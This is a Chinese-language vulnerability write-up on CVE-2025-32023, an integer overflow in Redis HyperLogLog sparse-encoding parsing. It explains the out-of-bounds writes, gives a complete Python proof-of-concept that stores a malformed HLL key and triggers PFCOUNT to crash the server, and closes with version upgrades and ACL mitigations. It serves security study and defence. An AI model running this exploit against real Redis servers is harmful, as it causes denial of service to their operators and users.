# 漏洞简介
Redis在处理稀疏编码（Sparse Encoding）的HyperLogLog数据结构时，存在一个整数溢出问题，攻击者通过构造溢出可以造成Redis服务崩溃甚至实现RCE。  
> POC 仅用于学习研究，请勿用于非法用途！！！
# 漏洞原理
HyperLogLog是Redis中用于基数统计的一种数据结构，为了节省内存，它有两种存储方式：密集(Dense)和稀疏(Sparse)，本次漏洞出在稀疏编码的解析逻辑上。    
* 正常的解析过程  
稀疏编码通过XZERO这种操作码来记录一连串连续的零值，它的解析逻辑类似一个循环，每解析一个操作码，就在一个叫做i的计数器上累加运行长度（Run Length），可以把这个过程理解为一个指针在逐个移动，i就是它当前的位置。  

* 漏洞如何触发：构造溢出  
构造了一个畸形的HyperLogLog，拼命地往数据里塞入了大量的XZERO操作码，每个XZERO操作码都代表HLL稀疏编码所允许的最大长度为0x4000的连续零值，当一个32位有符号整数i累加的值超过 2,147,483,647 (即32位有符号整数的最大值)后，就会发生整数溢出，i突然变成一个负数**，比如 -0x80000000 (这是最小的负数)。  

* 后果：危险的“负偏移”  
这个负数i可以被用来做两件危险的事：  
1. 栈溢出写 (max[i] = regval)：当解析VAL操作码时会执行max[i] = regval。如果i是负数，就意味着向max数组的前面（更低的内存地址）写入数据，这会造成栈溢出，通过精心布局，可以覆盖栈上的返回地址，从而控制程序执行流程。  
2. 堆溢出写 (hllDenseSetRegister)：另一个危险在于更新密集(dense)寄存器的宏HLL_DENSE_SET_REGISTER，它用来定位要修改的字节，利用负数i可以计算出指向当前对象之外的内存地址，实现堆溢出，破坏内存中其他关键结构。  

# 搭建靶场
在虚拟机部署Redis 8.0.2，本文章重点讨论漏洞知识，故不展示部署流程。  

# 漏洞复现
## POC
POC来源：https://www.exploit-db.com/exploits/52477  
本次漏洞通过python脚本复现，部分代码如下：  
```python
import redis
import sys

# --- 配置信息 ---
REDIS_HOST = 'localhost'  # Redis服务器地址
REDIS_PORT = 6379         # Redis服务器端口
REDIS_KEY = 'hll:exp'     # 存储恶意HLL数据的Redis键名

# HLL编码类型 (1 = 稀疏编码)
HLL_SPARSE = 1

def p8(value):
    """将整数转换为单字节"""
    return bytes([value])

def xzero(size):
    """
    为稀疏HLL构造一个'xzero'运行块:
    创建一个特定大小的零值运行长度编码条目
    """
    if not (1 <= size <= 0x4000):
        raise ValueError("Invalid xzero size: must be between 1 and 0x4000")
    size -= 1  # 运行长度减1，用于编码
    # 构造操作码: 高2位为01表示XZERO，低6位存储size的高位字节
    return p8(0b01_000000 | (size >> 8)) + p8(size & 0xff)  # 返回两字节的操作码

def build_malformed_hll():
    """
    Construct a malformed HLL payload that overflows internal counters.
    
    构造一个畸形的HLL负载，用于溢出内部计数器
    """
    payload = b'HYLL'                # HLL魔数头部，标识这是HyperLogLog数据
    payload += p8(HLL_SPARSE)        # 编码类型: 稀疏编码
    payload += p8(0) * 3             # 保留字段，填充3字节0
    payload += p8(0) * 8             # 未使用字段，填充8字节0填充对齐
    
    assert len(payload) == 0x10      # 验证头部大小为16字节
    
    # 关键部分: 添加足够多的XZERO运行块来触发整数溢出
    # 0x4000是XZERO能表示的最大长度，乘以0x20000次后累加会超过32位有符号整数最大值
    # 导致内部计数器 i 从正数溢出为负数 -0x80000000
    payload += xzero(0x4000) * 0x20000  # 当转换为有符号整数时等于 -0x80000000

    # 添加最后一个运行块来完成数据结构
    # 0b11111111 = 运行长度为4，寄存器值为0x20 (但这个值是畸形的)
    payload += p8(0b11111111)  # 运行长度=4, 寄存器值=0x20 (但这是畸形数据)

    return payload

def main():
    try:
        print(f"[*] 正在连接到 {REDIS_HOST}:{REDIS_PORT} 的Redis服务...")
        r = redis.Redis(REDIS_HOST, REDIS_PORT)

        print("[*] 正在构造畸形的HyperLogLog负载...")
        hll_payload = build_malformed_hll()

        print(f"[*] 正在写入畸形HLL数据到键: {REDIS_KEY}")
        r.set(REDIS_KEY, hll_payload)  # 将恶意负载存入Redis

        print("[*] 正在触发HLL合并操作 (pfcount)...")
        # 关键触发点: pfcount操作会解析HLL数据，触发整数溢出和越界写入
        r.pfcount(REDIS_KEY, REDIS_KEY)  # 对同一个key执行基数统计，触发漏洞

        print("[+] 漏洞利用触发成功 (Redis服务应已崩溃)")
    except Exception as e:
        print(f"[!] Exploit failed: {e}")
        print(f"[!] 漏洞利用失败: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
```

备注：如果Redis开启了认证，上面的脚本会执行失败，需要将REDIS_PASSWORD = 'your_password'添加到r = redis.Redis(...)的连接参数中。  
## 截图
![CVE-2025-32023-01](https://raw.githubusercontent.com/sanyunshiwoa/PersonalCyberspaceSecurityKnowledgeManagement/main//images/CVE-2025-32023-01.png)
![CVE-2025-32023-02](https://raw.githubusercontent.com/sanyunshiwoa/PersonalCyberspaceSecurityKnowledgeManagement/main//images/CVE-2025-32023-02.png)

小弟技能不足，本次仅能复现Redis服务崩溃场景，请各位大佬见谅，不过生产环境中即使仅触发崩溃也会造成拒绝服务攻击。  

# 漏洞加固
CVE-2025-32023属于高危漏洞但利用难度很高，真正实现RCE需要深入理解Redis源码中HLL稀疏编码的解析逻辑、Redis的内存管理机制、目标系统的ASLR/PIE等保护机制。  
推荐将Redis升级到官方发布的修复版本：  
8.0.3 或更高版本  
7.4.5 或更高版本  
7.2.10 或更高版本  
6.2.19 或更高版本  
如果不能立刻升级，可以通过Redis的ACL功能，禁止普通用户执行受影响的HLL命令：  
PFADD  
PFCOUNT  
PFMERGE  